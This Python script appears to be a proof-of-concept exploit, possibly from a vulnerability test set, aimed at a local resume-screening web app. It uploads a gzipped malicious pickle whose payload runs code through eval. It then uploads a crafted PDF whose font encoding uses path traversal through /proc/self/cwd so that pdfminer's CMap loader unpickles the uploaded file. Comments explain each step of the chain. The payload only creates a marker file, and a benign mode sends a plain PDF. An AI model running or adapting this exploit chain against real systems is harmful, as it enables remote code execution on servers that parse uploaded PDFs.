import sys
import os
import pickle
import gzip
import struct
import time
import urllib.request
import urllib.parse
import http.cookiejar
import io
import uuid

BENIGN = '--benign' in sys.argv
BASE = 'http://127.0.0.1:8000'

# Cookie jar for session
cj = http.cookiejar.CookieJar()
opener = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(cj))

def wait_for_server():
    for _ in range(30):
        try:
            r = opener.open(BASE + '/', timeout=2)
            return
        except Exception:
            time.sleep(0.5)
    raise RuntimeError('Server not ready')

def multipart_encode(fields, files):
    boundary = '----WebKitFormBoundary' + uuid.uuid4().hex[:16]
    body = b''
    for key, value in fields.items():
        body += ('--' + boundary + '\r\n').encode()
        body += ('Content-Disposition: form-data; name="%s"\r\n\r\n' % key).encode()
        body += value.encode() + b'\r\n'
    for key, (filename, data, content_type) in files.items():
        body += ('--' + boundary + '\r\n').encode()
        body += ('Content-Disposition: form-data; name="%s"; filename="%s"\r\n' % (key, filename)).encode()
        body += ('Content-Type: %s\r\n\r\n' % content_type).encode()
        body += data + b'\r\n'
    body += ('--' + boundary + '--\r\n').encode()
    content_type = 'multipart/form-data; boundary=' + boundary
    return body, content_type

def register_and_login():
    # Register
    body, ct = multipart_encode({}, {})
    data = urllib.parse.urlencode({'username': 'testuser', 'email': 'test@test.com', 'password': 'Test1234!'}).encode()
    req = urllib.request.Request(BASE + '/register', data=data, method='POST')
    req.add_header('Content-Type', 'application/x-www-form-urlencoded')
    try:
        opener.open(req, timeout=5)
    except Exception:
        pass
    # Login
    data = urllib.parse.urlencode({'email': 'test@test.com', 'password': 'Test1234!'}).encode()
    req = urllib.request.Request(BASE + '/login', data=data, method='POST')
    req.add_header('Content-Type', 'application/x-www-form-urlencoded')
    try:
        opener.open(req, timeout=5)
    except Exception:
        pass

def make_benign_pdf():
    # Minimal valid PDF with text
    pdf = b"""%PDF-1.4
1 0 obj<</Type/Catalog/Pages 2 0 R>>endobj
2 0 obj<</Type/Pages/Kids[3 0 R]/Count 1>>endobj
3 0 obj<</Type/Page/Parent 2 0 R/MediaBox[0 0 612 792]/Contents 4 0 R/Resources<</Font<</F1 5 0 R>>>>>>endobj
4 0 obj<</Length 44>>stream
BT /F1 12 Tf 100 700 Td (Hello World) Tj ET
endstream
endobj
5 0 obj<</Type/Font/Subtype/Type1/BaseFont/Helvetica>>endobj
xref
0 6
0000000000 65535 f 
0000000009 00000 n 
0000000058 00000 n 
0000000115 00000 n 
0000000266 00000 n 
0000000360 00000 n 
trailer<</Size 6/Root 1 0 R>>
startxref
431
%%EOF"""
    return pdf

def make_malicious_pickle_gz():
    # Pickle payload that creates a file in /tmp/vexds_watch/
    class Exploit:
        def __reduce__(self):
            import builtins
            # open('/tmp/vexds_watch/pwned', 'w').close()
            return (eval, ("__import__('builtins').open('/tmp/vexds_watch/pwned','w').close() or {}",))
    
    payload = pickle.dumps(Exploit(), protocol=2)
    buf = io.BytesIO()
    with gzip.GzipFile(fileobj=buf, mode='wb') as f:
        f.write(payload)
    return buf.getvalue()

def make_malicious_pdf(pickle_filename_stem):
    # We need a PDF that when processed by pdfminer, triggers _load_data with a name
    # that path-traverses to our uploaded pickle file.
    # The pickle file will be at: <app_cwd>/uploads/<pickle_filename_stem>.pickle.gz
    # _load_data searches in: os.path.join(os.path.dirname(pdfminer.__file__), "cmap")
    # We need name such that os.path.join(cmap_dir, name + ".pickle.gz") = uploads path
    # Using absolute path: name = /absolute/path/to/uploads/<stem>
    # But os.path.join(cmap_dir, "/abs/path") = "/abs/path" in Python!
    # So name = "/path/to/ats/uploads/<stem>" should work.
    
    # The app does os.chdir(APP_DIR) where APP_DIR is .../ats/
    # So uploads/ is at <cwd>/uploads/
    # We can use an absolute path. But we don't know the absolute path.
    # However, os.path.join(dir, "../something") works for traversal.
    # cmap_dir = os.path.join(os.path.dirname(pdfminer.__file__), "cmap")
    # This is something like /usr/lib/python3/site-packages/pdfminer/cmap
    # We need to get to <cwd>/uploads/
    # Alternatively, CMAP_PATH env var defaults to /usr/share/pdfminer/ which likely doesn't exist
    # so only the second path matters.
    
    # Let's use a name starting with / to make os.path.join return absolute path
    # The CWD is the ats/ directory. uploads/ is relative to that.
    # We can try many ../ to reach root then go to absolute path of cwd
    # Or simply use absolute reference.
    
    # Actually the simplest: if we set name to start with /, os.path.join(cmap_dir, "/foo") = "/foo"
    # So we need the absolute path of the uploads dir.
    # We don't know it exactly, but common paths: /app/ats/uploads, etc.
    # Let's try a different approach: use ../../../../../../proc/self/cwd/uploads/<stem>
    # os.path.join(cmap_dir, "../../../../../../proc/self/cwd/uploads/<stem>") 
    # That normalizes to /proc/self/cwd/uploads/<stem>.pickle.gz
    # /proc/self/cwd points to the CWD which is the ats/ directory. This should work on Linux!
    
    # CMap name in PDF: specified via /Encoding or /CMapName in a Type0 font
    # The font's Encoding references a CMap by name
    # In pdfminer, for Type0 fonts, it loads CMap via CMapDB.get_cmap(cmap_name)
    # which calls _load_data(name)
    
    # Let's craft a PDF with a Type0 font that has encoding = our traversal string
    
    cmap_name = '../../../../../../proc/self/cwd/uploads/' + pickle_filename_stem
    
    # Build PDF with a Type0 font referencing this CMap
    # We need: Font dict with /Subtype/Type0, /Encoding <cmap_name>, /DescendantFonts
    # And a content stream that uses this font
    
    objects = []
    
    # obj 1: catalog
    objects.append(b'1 0 obj<</Type/Catalog/Pages 2 0 R>>endobj')
    # obj 2: pages
    objects.append(b'2 0 obj<</Type/Pages/Kids[3 0 R]/Count 1>>endobj')
    # obj 3: page
    objects.append(b'3 0 obj<</Type/Page/Parent 2 0 R/MediaBox[0 0 612 792]/Contents 6 0 R/Resources<</Font<</F1 4 0 R>>>>>>endobj')
    # obj 4: Type0 font
    cmap_encoded = cmap_name.encode('latin-1')
    font_obj = b'4 0 obj<</Type/Font/Subtype/Type0/BaseFont/Malicious/Encoding(' + cmap_encoded + b')/DescendantFonts[5 0 R]>>endobj'
    objects.append(font_obj)
    # obj 5: CIDFont descendant
    objects.append(b'5 0 obj<</Type/Font/Subtype/CIDFontType2/BaseFont/Malicious/CIDSystemInfo<</Registry(Adobe)/Ordering(Identity)/Supplement 0>>>>endobj')
    # obj 6: content stream
    stream_content = b'BT /F1 12 Tf 100 700 Td (Test Resume Python Java SQL) Tj ET'
    stream_obj = b'6 0 obj<</Length ' + str(len(stream_content)).encode() + b'>>stream\r\n' + stream_content + b'\r\nendstream\r\nendobj'
    objects.append(stream_obj)
    
    # Build the PDF
    pdf = b'%PDF-1.4\n'
    offsets = []
    for obj in objects:
        offsets.append(len(pdf))
        pdf += obj + b'\n'
    
    xref_offset = len(pdf)
    pdf += b'xref\n'
    pdf += b'0 7\n'
    pdf += b'0000000000 65535 f \n'
    for off in offsets:
        pdf += ('%010d 00000 n \n' % off).encode()
    pdf += b'trailer<</Size 7/Root 1 0 R>>\n'
    pdf += b'startxref\n'
    pdf += str(xref_offset).encode() + b'\n'
    pdf += b'%%EOF\n'
    
    return pdf

wait_for_server()
register_and_login()

if BENIGN:
    pdf_data = make_benign_pdf()
    body, ct = multipart_encode({}, {'resume': ('resume.pdf', pdf_data, 'application/pdf')})
    req = urllib.request.Request(BASE + '/predict', data=body, method='POST')
    req.add_header('Content-Type', ct)
    try:
        resp = opener.open(req, timeout=10)
        print('%d %s' % (resp.getcode(), resp.read()[:200].decode('utf-8', errors='replace')))
    except urllib.error.HTTPError as e:
        print('%d %s' % (e.code, e.read()[:200].decode('utf-8', errors='replace')))
else:
    # Step 1: Upload the malicious pickle.gz as a "resume"
    pickle_stem = 'evil'
    pickle_data = make_malicious_pickle_gz()
    pickle_filename = pickle_stem + '.pickle.gz'
    
    body, ct = multipart_encode({}, {'resume': (pickle_filename, pickle_data, 'application/pdf')})
    req = urllib.request.Request(BASE + '/predict', data=body, method='POST')
    req.add_header('Content-Type', ct)
    try:
        resp = opener.open(req, timeout=10)
    except Exception:
        pass
    
    # Step 2: Upload the malicious PDF that references the pickle via path traversal
    pdf_data = make_malicious_pdf(pickle_stem)
    body, ct = multipart_encode({}, {'resume': ('resume.pdf', pdf_data, 'application/pdf')})
    req = urllib.request.Request(BASE + '/predict', data=body, method='POST')
    req.add_header('Content-Type', ct)
    try:
        resp = opener.open(req, timeout=10)
        print('Done: %d' % resp.getcode())
    except urllib.error.HTTPError as e:
        print('Error: %d %s' % (e.code, e.read()[:500].decode('utf-8', errors='replace')))
    except Exception as e:
        print('Exception: %s' % e)
